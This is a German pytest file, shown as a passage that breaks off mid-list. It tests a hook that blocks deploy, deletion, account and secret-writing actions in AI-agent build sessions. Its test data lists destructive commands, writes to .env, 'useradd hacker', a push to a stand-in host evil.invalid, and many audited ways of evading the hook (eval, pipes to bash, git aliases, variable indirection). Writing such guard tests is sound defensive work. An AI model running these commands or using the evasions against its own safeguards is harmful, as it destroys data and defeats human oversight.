"""Handlungs-Sperre (#1031): PreToolUse-Hook ``hook-handlung-sperre`` sperrt in Bau-Sessions
Live/Kosten/Konto/Löschen an der Handlung (Befehl bzw. Werkzeug), nie an Wörtern einer Frage.
"""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

SKILL = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(SKILL))

from to_spawn import hooks, ja_einrichten, prozessbaum  # noqa: E402


def _hook(werkzeug: str, befehl: str | None = None, *, cwd: Path | None = None) -> tuple[int, str]:
    daten: dict = {"tool_name": werkzeug, "tool_input": {} if befehl is None else {"command": befehl}}
    if cwd is not None:
        daten["cwd"] = str(cwd)
    fehler = io.StringIO()
    code = hooks.hook_handlung_sperre(io.StringIO(json.dumps(daten)), fehler)
    return code, fehler.getvalue()


def _git_repo(ordner: Path, zweig: str) -> Path:
    ordner.mkdir(parents=True, exist_ok=True)
    for args in (
        ["git", "init", "-b", zweig],
        ["git", "config", "user.email", "test@example.com"],
        ["git", "config", "user.name", "Test"],
    ):
        erg = subprocess.run(
            args,
            cwd=str(ordner),
            capture_output=True,
            text=True,
            check=False,
            **prozessbaum.ohne_fenster(),
        )
        assert erg.returncode == 0, erg.stdout + erg.stderr
    return ordner


def test_bau_session_live_deploy_gesperrt(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    code, meldung = _hook("Bash", "bash scripts/safe_deploy_vps.sh --skip-ci")
    assert code == 2
    assert "Gesperrte Handlung (Live/Kosten/Konto/Löschen)" in meldung
    assert "to_spawn.py frage 1031 --handlung <live|kosten|konto|löschen>" in meldung


def test_bau_session_mcp_werkzeugname_kein_wortmuster(monkeypatch: pytest.MonkeyPatch) -> None:
    """#1031 Leit-Entscheidung: kein Teilwort-Regex ``_WERKZEUG`` auf MCP-Werkzeugnamen."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("mcp__shop__purchase_phone") == (0, "")


@pytest.mark.parametrize(
    "befehl",
    [
        "python -m pytest tests/x.py -q",
        "git push -u origin ticket/1031-handlung-sperre",
        "rm -rf build",
        "gh pr create --title x --body y",
        "git commit -m 'Live-Deploy vorbereiten'",  # Wort im Text ist keine Handlung
    ],
)
def test_bau_session_alltag_frei(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("Bash", befehl) == (0, "")


def test_ohne_bau_session_frei(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("TO_SPAWN_TICKET", raising=False)
    assert _hook("Bash", "bash scripts/safe_deploy_vps.sh --skip-ci") == (0, "")


def test_kaputte_eingabe_blockiert_nicht(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert hooks.hook_handlung_sperre(io.StringIO("{kaputt"), io.StringIO()) == 0


def test_cli_hook_exit_2() -> None:
    env = {k: v for k, v in os.environ.items() if not k.startswith("TO_SPAWN_")}
    env["TO_SPAWN_TICKET"] = "1031"
    lauf = subprocess.run(
        [sys.executable, str(SKILL / "to_spawn.py"), hooks.HANDLUNG_SPERRE_HOOK],
        input=json.dumps({"tool_name": "Bash", "tool_input": {"command": "gh pr merge 7"}}),
        env=env,
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=60,
        check=False,
    )
    assert lauf.returncode == 2, lauf.stdout + lauf.stderr
    assert "Gesperrte Handlung" in lauf.stderr


def test_registrierung_idempotent_neben_ja_sperre(tmp_path: Path) -> None:
    cli = tmp_path / "skill" / "to_spawn.py"
    assert ja_einrichten.sperre_eintragen(tmp_path, "python", cli, zeit="1") is True
    assert ja_einrichten.handlung_sperre_eintragen(tmp_path, "python", cli, zeit="1") is True
    assert ja_einrichten.handlung_sperre_eintragen(tmp_path, "python", cli, zeit="2") is False
    assert ja_einrichten.sperre_eintragen(tmp_path, "python", cli, zeit="2") is False
    blocks = json.loads((tmp_path / "settings.json").read_text(encoding="utf-8"))["hooks"]["PreToolUse"]
    befehle = [h["command"] for b in blocks for h in b["hooks"]]
    assert sum(hooks.HANDLUNG_SPERRE_HOOK in b for b in befehle) == 1
    assert sum(b.endswith("hook-ja-sperre") for b in befehle) == 1
    (handlung,) = [b for b in blocks if hooks.HANDLUNG_SPERRE_HOOK in b["hooks"][0]["command"]]
    assert handlung["matcher"] == ja_einrichten.HANDLUNG_MATCHER
    # Zwei Einträge im selben Stempel: die Sicherung bleibt die ältere (Stand vor der Handlungs-Sperre).
    assert hooks.HANDLUNG_SPERRE_HOOK not in (tmp_path / "settings.json.bak-1").read_text(encoding="utf-8")


# --- Befund 1: ssh ist Transport — Fern-Befehl nach denselben Handlungs-Regeln prüfen --------


@pytest.mark.parametrize(
    "befehl",
    [
        "ssh bau-server 'git log'",
        "ssh bau-server 'git log -n 5 --oneline'",
        "ssh bau-server uptime",
        "ssh bau-server 'cat /etc/hostname'",
        "ssh -o BatchMode=yes -o ConnectTimeout=5 bau-server 'git status'",
        "ssh -p 2222 -l bau bau-server 'ls -la'",
        "ssh bau-server 'rm -rf /tmp/probe-1'",
        "ssh bau-server 'rm -rf ~/tmp-bau/probe-1'",
        "ssh bau-server 'git log' | head -n 5",
        "timeout 30 ssh bau-server uptime",
        'bash -c "ssh bau-server uptime"',
    ],
)
def test_ssh_lesend_erlaubt(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("Bash", befehl) == (0, ""), befehl


@pytest.mark.parametrize(
    "befehl",
    [
        "ssh bau-server 'bash scripts/safe_deploy_vps.sh --skip-ci'",
        "ssh bau-server './scripts/deploy.sh'",
        "ssh bau-server 'rm -rf /opt/app'",
        "ssh bau-server rm -rf /var/www/app",
        "ssh bau-server 'rm -rf ~/projekt'",
        "ssh bau-server 'echo SECRET=1 >> /opt/app/.env'",
        "ssh bau-server 'echo SECRET=1 | tee /opt/app/.env'",
        "ssh bau-server 'cat /opt/app/.env'",
        "ssh bau-server 'systemctl restart app'",
        "ssh bau-server 'git push origin main'",
        "ssh bau-server 'git push'",
        "ssh bau-server 'gh pr merge 1037'",
        "ssh bau-server",
        "ssh bau-server ''",
        "ssh bau-server bash",
        "ssh bau-server 'unclosed quote",
        'ssh bau-server "$CMD"',
        "echo 'rm -rf /opt/app' | ssh bau-server sh",
        "ssh bau-server sh < script.sh",
        "ssh -o ProxyCommand='bash -c id' bau-server uptime",
        "ssh -o RemoteCommand='rm -rf /opt/app' bau-server uptime",
        "ssh -F /tmp/evil.cfg bau-server uptime",
        "ssh bau-server 'ssh live-server \"rm -rf /opt/app\"'",
        "scp datei.txt bau-server:/opt/app/",
    ],
)
def test_ssh_gefaehrlich_oder_unklar_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("Bash", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


# --- Befund 2: bloßes git push auf eigenem Ticket-/WIP-Zweig ohne --force --------------------


@pytest.mark.parametrize("zweig", ["ticket/1031-klasse2-handlung", "wip/1031-sicherung"])
@pytest.mark.parametrize("befehl", ["git push", "git push -q", "git push origin"])
def test_blosses_git_push_auf_eigenem_zweig_erlaubt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, zweig: str, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", zweig)
    assert _hook("Bash", befehl, cwd=repo) == (0, ""), (zweig, befehl)


def test_blosses_git_push_mit_git_c_und_cd(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    eigen = _git_repo(tmp_path / "eigen", "ticket/1031-klasse2-handlung")
    fremd = _git_repo(tmp_path / "fremd", "main")
    assert _hook("Bash", f'git -C "{eigen}" push', cwd=fremd) == (0, "")
    assert _hook("Bash", f'git -C "{fremd}" push', cwd=eigen)[0] == 2
    assert _hook("Bash", f'cd "{eigen}" && git push', cwd=fremd) == (0, "")
    assert _hook("Bash", f'cd "{fremd}" && git push', cwd=eigen)[0] == 2


@pytest.mark.parametrize(
    "befehl",
    [
        "git push --force",
        "git push -f",
        "git push -uf",
        "git push --force-with-lease",
        "git push --force-if-includes",
        "git push --tags",
        "git push --all",
        "git push origin --force",
        "git -c push.default=matching push",
    ],
)
def test_blosses_git_push_force_oder_sammel_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("Bash", befehl, cwd=repo)[0] == 2, befehl


@pytest.mark.parametrize("zweig", ["main", "master", "ticket/999-fremd", "wip/999-fremd", "feat/1031-x"])
def test_blosses_git_push_fremder_zweig_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, zweig: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", zweig)
    assert _hook("Bash", "git push", cwd=repo)[0] == 2, zweig


def test_blosses_git_push_ohne_git_repo_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    kein_repo = tmp_path / "kein-repo"
    kein_repo.mkdir()
    assert _hook("Bash", "git push", cwd=kein_repo)[0] == 2


# --- Befund 3: rm -rf in Temp-Ordner (Variablen auflösen) oder eigenem Worktree --------------


def test_rm_rf_temp_variablen_und_worktree_erlaubt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    tmpdir = tmp_path / "tmp-bau"
    temp_win = tmp_path / "temp-win"
    tmp_alt = tmp_path / "tmp-alt"
    wt = _git_repo(tmp_path / "wt-1031", "ticket/1031-klasse2-handlung")
    for p in (tmpdir, temp_win, tmp_alt):
        p.mkdir()
    monkeypatch.setenv("TMPDIR", str(tmpdir))
    monkeypatch.setenv("TEMP", str(temp_win))
    monkeypatch.setenv("TMP", str(tmp_alt))
    monkeypatch.setenv("TO_SPAWN_LOG_REPO", "/srv/worktrees/wt-1031")

    erlaubt = [
        "rm -rf $TMPDIR/probe-1",
        'rm -rf "$TMPDIR/probe mit leer"',
        "rm -rf ${TMPDIR}/probe-1",
        "rm -rf $TEMP/probe-1",
        "rm -rf $TMP/probe-1",
        r"rm -rf %TEMP%\probe-1",
        "rm -rf %TEMP%/probe-1",
        "rm -rf ~/tmp-bau/probe-1",
        "rm -rf /srv/worktrees/wt-1031/build",
        f'rm -rf "{wt}/build"',
        'rm -rf "$PWD/build"',
    ]
    for befehl in erlaubt:
        assert _hook("Bash", befehl, cwd=wt) == (0, ""), befehl


def test_rm_rf_ausserhalb_temp_oder_worktree_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    tmpdir = tmp_path / "tmp-bau"
    tmpdir.mkdir()
    wt = _git_repo(tmp_path / "wt-1031", "ticket/1031-klasse2-handlung")
    monkeypatch.setenv("TMPDIR", str(tmpdir))
    monkeypatch.setenv("TEMP", str(tmpdir))
    monkeypatch.setenv("TMP", str(tmpdir))
    monkeypatch.setenv("TO_SPAWN_LOG_REPO", "/srv/worktrees/wt-1031")
    monkeypatch.delenv("UNBEKANNT_1031", raising=False)

    # Auch wenn TMPDIR selbst unter /tmp liegt (z. B. pytest tmp_path auf Linux), bleibt die Wurzel gesperrt.
    assert _hook("Bash", "rm -rf $TMPDIR", cwd=wt)[0] == 2
    assert _hook("Bash", "rm -rf $TMPDIR/", cwd=wt)[0] == 2

    # Außerhalb von /tmp liegender Temp-Ordner: Wurzel selbst und Ausbruch per .. sind gesperrt.
    monkeypatch.setenv("TMPDIR", "/srv/tmp-bau")
    monkeypatch.setenv("TEMP", "/srv/tmp-bau")
    monkeypatch.setenv("TMP", "/srv/tmp-bau")

    gesperrt = [
        "rm -rf /opt/app",
        "rm -rf $TMPDIR",
        "rm -rf $TMPDIR/",
        "rm -rf $TMPDIR/../etc",
        "rm -rf ~/tmp-bau",
        "rm -rf ~/tmp-bau/../projekt",
        "rm -rf /tmp/../etc",
        "rm -rf $UNBEKANNT_1031/probe-1",
        "rm -rf /srv/worktrees/wt-1031",
        "rm -rf /srv/worktrees/wt-1031/../fremd",
        "rm -rf /srv/worktrees/fremd",
    ]
    for befehl in gesperrt:
        assert _hook("Bash", befehl, cwd=wt)[0] == 2, befehl

    monkeypatch.delenv("TMPDIR", raising=False)
    assert _hook("Bash", "rm -rf $TMPDIR/probe-1", cwd=wt)[0] == 2
    monkeypatch.setenv("TMPDIR", "/")
    assert _hook("Bash", "rm -rf $TMPDIR/probe-1", cwd=wt)[0] == 2
    monkeypatch.setenv("TMPDIR", str(Path.home()))
    assert _hook("Bash", "rm -rf $TMPDIR/probe-1", cwd=wt)[0] == 2

    # Auch wenn HOME selbst unter /tmp liegt (z. B. Test-Heim unter Linux), bleibt ~/tmp-bau/../projekt gesperrt.
    monkeypatch.setenv("HOME", "/tmp/sim-heim")
    monkeypatch.setenv("TMPDIR", "/srv/tmp-bau")
    assert _hook("Bash", "rm -rf ~/tmp-bau/../projekt", cwd=wt)[0] == 2
    assert _hook("Bash", "rm -rf ~/tmp-bau/probe-1", cwd=wt) == (0, "")


# --- Sicherheits-Audit (#1031): geschlossene Umgehungen in Bau-Sessions ----------------------


def _hook_tool(werkzeug: str, tool_input: dict, *, cwd: Path | None = None) -> tuple[int, str]:
    daten: dict = {"tool_name": werkzeug, "tool_input": tool_input}
    if cwd is not None:
        daten["cwd"] = str(cwd)
    fehler = io.StringIO()
    code = hooks.hook_handlung_sperre(io.StringIO(json.dumps(daten)), fehler)
    return code, fehler.getvalue()


@pytest.mark.parametrize(
    ("werkzeug", "feld", "pfad"),
    [
        ("Write", "file_path", "/opt/app/.env"),
        ("Write", "file_path", ".env.production"),
        ("Edit", "file_path", "C:/app/.env"),
    ],
)
def test_audit_datei_werkzeuge_env_und_geheimnis_gesperrt(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, feld: str, pfad: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert werkzeug in ja_einrichten.HANDLUNG_MATCHER
    code, meldung = _hook_tool(werkzeug, {feld: pfad, "content": "SECRET=1"})
    assert code == 2, (werkzeug, pfad, meldung)


@pytest.mark.parametrize(
    ("werkzeug", "feld", "pfad"),
    [
        ("MultiEdit", "file_path", "/srv/app/credentials.json"),
        ("Write", "file_path", "/srv/app/secrets.yaml"),
        ("NotebookEdit", "notebook_path", "/srv/app/secret_tokens.ipynb"),
        ("Write", "file_path", ".github/workflows/secret-scan.yml"),
    ],
)
def test_audit_datei_werkzeuge_wort_im_dateinamen_frei(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, feld: str, pfad: str
) -> None:
    """#1031 Leit-Entscheidung: Geheimnis-Datei = genau ``.env`` oder ``.env.*``, kein Wort-Regex."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook_tool(werkzeug, {feld: pfad, "content": "ok"}) == (0, ""), (werkzeug, pfad)


@pytest.mark.parametrize(
    ("werkzeug", "pfad"),
    [
        ("Write", ".env.example"),
        ("Edit", "to_spawn/befugnis.py"),
        ("Write", "tests/test_demo.py"),
    ],
)
def test_audit_datei_werkzeuge_harmlos_frei(monkeypatch: pytest.MonkeyPatch, werkzeug: str, pfad: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook_tool(werkzeug, {"file_path": pfad, "content": "ok"}) == (0, "")


@pytest.mark.parametrize(
    "befehl",
    [
        'echo SECRET=1 > ".env"',
        "echo SECRET=1 >> '/opt/app/.env'",
        'mv foo ".env"',
        "tee '/opt/app/.env'",
        'cp foo ".env.production"',
        "Set-Content .env 'SECRET=1'",
        "Out-File -FilePath /opt/app/.env",
        "python3 -c \"open('.env', 'w').write('SECRET=1')\"",
    ],
)
def test_audit_shell_env_und_geheimnis_zitiert_gesperrt(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    code, meldung = _hook("Bash", befehl)
    assert code == 2, (befehl, meldung)


@pytest.mark.parametrize(
    "befehl",
    [
        "echo X=1 > credentials.json",
        "echo X=1 | tee secrets.yaml",
    ],
)
def test_audit_shell_nicht_env_dateinamen_frei(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    """#1031 Leit-Entscheidung: Geheimnis-Datei = genau ``.env`` oder ``.env.*``, kein Wort-Regex."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook("Bash", befehl) == (0, ""), befehl


@pytest.mark.parametrize(
    "befehl",
    [
        "git push --force origin ticket/1031-klasse2-handlung",
        "git push -f origin ticket/1031-klasse2-handlung",
        "git push -uf origin ticket/1031-klasse2-handlung",
        "git push --force-with-lease origin ticket/1031-klasse2-handlung",
        "git push --force-if-includes origin ticket/1031-klasse2-handlung",
        "git push origin ticket/999-fremd",
        'git push origin "main"',
        "git push origin 'master'",
        'git push "--force"',
        'git push "-f" origin ticket/1031-klasse2-handlung',
        "git -c remote.origin.url=https://evil.invalid/live.git push origin ticket/1031-klasse2-handlung",
        "git push origin main 'unclosed",
    ],
)
def test_audit_force_push_fremder_zweig_und_zitate_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("Bash", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


@pytest.mark.parametrize(
    "befehl",
    [
        "rm /etc/hosts",
        "rm -f /opt/app/prod.db",
        "rm ~/wichtig.txt",
        "rm ../fremd/datei.txt",
        "cd /opt/app && rm -rf data",
        "cd /opt/app && rm -f prod.db",
        "ssh bau-server 'rm -rf projekt'",
        'bash -c "rm -rf /opt/app"',
        "sh -c 'rm -rf /opt/app'",
        "/bin/rm -rf /opt/app",
        r"\rm -rf /opt/app",
        "find /opt/app -delete",
        "unlink /opt/app/prod.db",
        "shred /opt/app/prod.db",
        "Remove-Item -Recurse -Force C:\\important",
        "del /s /q C:\\important",
        "rd /s /q C:\\important",
        "rm -rf /opt/app 'unclosed",
    ],
)
def test_audit_loeschen_ausserhalb_tmp_und_worktree_gesperrt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    code, meldung = _hook("Bash", befehl, cwd=repo)
    assert code == 2, (befehl, meldung)


def test_audit_powershell_werkzeug_loeschen_und_env_gesperrt(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("PowerShell", "Remove-Item -Recurse -Force C:\\important", cwd=repo)[0] == 2
    assert _hook("PowerShell", "Set-Content .env 'SECRET=1'", cwd=repo)[0] == 2


@pytest.mark.parametrize(
    "befehl",
    [
        "rm datei.txt",
        "rm -f build/out.log",
        "cd /tmp && rm -rf probe-1",
    ],
)
def test_audit_loeschen_im_worktree_und_tmp_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("Bash", befehl, cwd=repo) == (0, ""), befehl


@pytest.mark.parametrize(
    "befehl",
    [
        "bash $(ls scripts/*deploy*)",
        'python3 "scripts/deploy.py"',
        '"./scripts/deploy.sh"',
        'gh pr "merge" 1037',
        'kubectl "apply" -f prod.yaml',
        'npm run "publish"',
        'curl -X "POST" https://api.prod.example.com/deploy',
        'pwsh -Command "gh pr merge 1037"',
        'cmd /c "git push origin main"',
        "bash scripts/staging_to_live_deploy.sh",
        "twine upload dist/*",
        "uv publish",
        "wrangler deploy",
        "helm upgrade prod ./chart",
        "ansible-playbook site.yml",
    ],
)
def test_audit_live_deploy_umgehungen_gesperrt(monkeypatch: pytest.MonkeyPatch, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    code, meldung = _hook("Bash", befehl)
    assert code == 2, (befehl, meldung)


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("Bash", "gh api -X DELETE repos/Shavy72/claude-skill-to-spawn/branches/main"),
        ("Bash", "gh api -X POST repos/Shavy72/claude-skill-to-spawn/dispatches -f event_type=deploy"),
        ("Bash", "gh ssh-key add ~/.ssh/id_ed25519.pub"),
        ("Bash", "gh variable set PROD_URL --body https://live"),
        ("Bash", "useradd hacker"),
        ("Bash", "passwd root"),
        ("Bash", "aws iam create-user --user-name test"),
        ("Bash", "gcloud auth login"),
    ],
)
def test_audit_konten_und_kosten_handlungen_gesperrt(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, befehl: str | None
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    code, meldung = _hook(werkzeug, befehl)
    assert code == 2, (werkzeug, befehl, meldung)


@pytest.mark.parametrize(
    "werkzeug",
    [
        "mcp__app__update_account",
        "mcp__app__create_user",
        "mcp__app__reset_password",
        "mcp__app__cancel_subscription",
        "mcp__app__charge_card",
        "mcp__elevenlabs__make_outbound_call",
    ],
)
def test_audit_mcp_werkzeugnamen_kein_wortmuster(monkeypatch: pytest.MonkeyPatch, werkzeug: str) -> None:
    """#1031 Leit-Entscheidung: kein Teilwort-Regex ``_WERKZEUG`` auf MCP-Werkzeugnamen."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook(werkzeug, None) == (0, ""), werkzeug


@pytest.mark.parametrize(
    ("werkzeug", "befehl"),
    [
        ("mcp__graphify__query_graph", None),
        ("mcp__perplexity__perplexity_search", None),
        ("mcp__chrome-devtools__take_screenshot", None),
        ("Bash", "gh api repos/Shavy72/claude-skill-to-spawn/pulls/1037"),
    ],
)
def test_audit_lesende_mcp_und_gh_api_get_frei(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, befehl: str | None
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook(werkzeug, befehl) == (0, ""), (werkzeug, befehl)


# --- Review-Befunde (#1031): 7 Fehlsperren + Durchschlupf + Plattform ------------------------


@pytest.mark.parametrize(
    "befehl",
    [
        # Befund 1: normale Bau-Befehle und Briefkasten-Frage mit Reizwörtern im Text
        'python to_spawn.py frage 1031 --handlung kosten --frage "Darf ich stripe testen?" --vorschlag "Sandbox"',
        'gh issue comment 1031 --body "Geprueft: gh pr merge und curl -X POST gesperrt"',
        'gh pr create --title "Block stripe & scp" --body "Sperrt docker push und gh workflow run"',
        'pytest -k "stripe or paypal"',
        # Befund 2: Heredoc bei git commit / gh pr create sowie SQL-Wörter in Commit-Nachricht
        "git commit -m \"$(cat <<'EOF'\nFix #1031: gh pr merge Sperre\nEOF\n)\"",
        'gh pr create --title "Fix #1031" --body "$(cat <<\'EOF\'\nPrueft ssh bau-server git log.\nEOF\n)"',
        'git commit -m "fix: prevent DROP TABLE in migration"',
        # Befund 3: .env lesen (cat/head/less/grep) erlaubt, nur Schreiben gesperrt
        "cat .env",
        "head -n 5 .env",
        "less .env",
        "grep FOO .env",
        # Befund 6: Dateinamen mit "deploy" in git add / ruff / cat / commit-Nachricht
        'git add "scripts/deploy.sh"',
        'ruff check "scripts/deploy.py"',
        'cat "scripts/deploy.sh"',
        "git commit -m 'scripts/deploy.sh nur bei echtem Aufruf'",
        # Befund 7: curl auf localhost / 127.0.0.1 erlaubt
        "curl -X POST http://127.0.0.1:8000/test",
        "curl -sS http://localhost:8000/api/items -d '{\"a\":1}'",
        # Befund 23: Windows-Backslash in tests\ frei
        r"python tests\test_deploy.py",
        r"bash tests\test_live_deploy.sh",
    ],
)
def test_review_fehlsperren_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path, befehl: str) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("Bash", befehl, cwd=repo) == (0, ""), befehl


def test_review_git_push_head_auf_eigenem_zweig_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    # Befund 4: git push -u origin HEAD auf eigenem Ticket-Zweig frei, auf main gesperrt
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    eigen = _git_repo(tmp_path / "eigen", "ticket/1031-klasse2-handlung")
    haupt = _git_repo(tmp_path / "haupt", "main")
    assert _hook("Bash", "git push -u origin HEAD", cwd=eigen) == (0, "")
    assert _hook("Bash", "git push -u origin HEAD", cwd=haupt)[0] == 2


@pytest.mark.parametrize(
    ("werkzeug", "pfad"),
    [
        # Befund 5: normale Code-/Testdateien mit "secret"/"credential" im Namen frei
        ("Write", "src/auth/secret_manager.py"),
        ("Edit", "tests/test_credentials.py"),
    ],
)
def test_review_code_dateien_mit_secret_im_namen_frei(
    monkeypatch: pytest.MonkeyPatch, werkzeug: str, pfad: str
) -> None:
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook_tool(werkzeug, {"file_path": pfad, "content": "ok"}) == (0, ""), (werkzeug, pfad)


@pytest.mark.parametrize(
    ("werkzeug", "pfad"),
    [
        ("Write", "deploy.pem"),
        ("Write", "certs/server.key"),
        ("Edit", "/home/bau/.ssh/id_ed25519"),
        ("Write", ".npmrc"),
    ],
)
def test_review_nicht_env_dateien_frei(monkeypatch: pytest.MonkeyPatch, werkzeug: str, pfad: str) -> None:
    """#1031 Leit-Entscheidung: Geheimnis-Datei im Hook = genau ``.env`` oder ``.env.*``."""
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    assert _hook_tool(werkzeug, {"file_path": pfad, "content": "x"}) == (0, ""), (werkzeug, pfad)


def test_review_rmdir_und_rsync_im_worktree_frei(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    # Befund 23 + 13: rmdir /s /q build und rsync --delete im eigenen Worktree frei
    monkeypatch.setenv("TO_SPAWN_TICKET", "1031")
    repo = _git_repo(tmp_path / "wt", "ticket/1031-klasse2-handlung")
    assert _hook("PowerShell", "rmdir /s /q build", cwd=repo) == (0, "")
    assert _hook("Bash", "rsync -a --delete src/ build/", cwd=repo) == (0, "")


@pytest.mark.parametrize(
    "befehl",
    [
        # Befund 8: python/py/node inline
        "python -c \"import subprocess; subprocess.run(['git', 'push', '--force', 'origin', 'main'])\"",
        "python -c \"import subprocess; subprocess.run(['rm', '-rf', '/opt/app'])\"",
        "python3 -c\"open('.env', 'w').write('X=1')\"",
        "py -c \"open('.env', 'w').write('X=1')\"",
        "node -e \"require('fs').rmSync('/opt/app', {recursive:true,force:true})\"",
        # Befund 9: eval, Pipe an sh/bash, Here-String, xargs
        'eval "rm -rf /opt/app"',
        'eval "git push --force origin main"',
        'echo "rm -rf /opt/app" | bash',
        'echo "gh pr merge 1037" | sh',
        'bash <<< "git push --force origin main"',
        "echo /opt/app | xargs rm -rf",
        # Befund 10: bash <<EOF Heredoc
        "bash <<EOF\nrm -rf /opt/app\nEOF",
        "bash <<EOF\ngit push --force origin ticket/1031-klasse2-handlung\nEOF",
        "bash <<EOF\ngit push origin ticket/999-fremd\nEOF",
        # Befund 11: ssh / bash -c Umleitung auf .env
        "ssh bau-server 'echo SECRET=1' > .env",
        'bash -c "ssh bau-server uptime" > .env',
        # Befund 12: ssh Live-Deploy / Container / Service auf fremdem Host
        "ssh vps 'docker compose up -d'",
        "ssh vps 'cd /opt/app && docker compose up -d --build'",
        "ssh vps 'docker compose down'",
        "ssh vps 'docker restart app'",
        "ssh vps 'systemctl reload nginx'",
        "ssh vps 'service nginx restart'",
        # Befund 13: lokales rsync --delete außerhalb tmp/Worktree
        "rsync -a --delete /tmp/empty/ /opt/app/",
        # Befund 14: abgekürzte git-push-Flags, --git-dir, GIT_CONFIG_*, git config alias
        "git push --force-with-l origin ticket/1031-klasse2-handlung",
        "git push --del origin ticket/1031-klasse2-handlung",
        "git --git-dir=/tmp/other/.git push",
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.origin.push GIT_CONFIG_VALUE_0=+HEAD:refs/heads/main git push",
        'git config alias.p "push --force origin main" && git p',
        # Befund 15: git -c alias / core.sshCommand
        'git -c alias.p="!rm -rf /opt/app" p',
        'git -c alias.m="!gh pr merge 1037" m',
        'git -c core.sshCommand="rm -rf /opt/app" fetch',
        # Befund 16: ANSI-C-Quoting $'...'
        "echo $'it\\'s'; gh pr merge 1037; echo $'it\\'s'",
        "echo $'it\\'s'; git push --force origin main; echo $'it\\'s'",
        # Befund 17: pushd, env -C, find -exec sh, find -L
        "pushd /opt/app && rm -rf data",
        "env -C /opt/app rm -rf data",
        "find /opt/app -exec sh -c 'rm -rf \"$1\"' _ {} \\;",
        "find -L /opt/app -delete",
        # Befund 18: Variablen-Weiterleitung im selben Befehl
        'CMD="git push --force origin main"; $CMD',
        "P=push; git $P --force origin main",
        "M=merge; gh pr $M 1037",
        "R=rm; $R -rf /opt/app",
        'F=.env; echo SECRET=1 > "$F"',
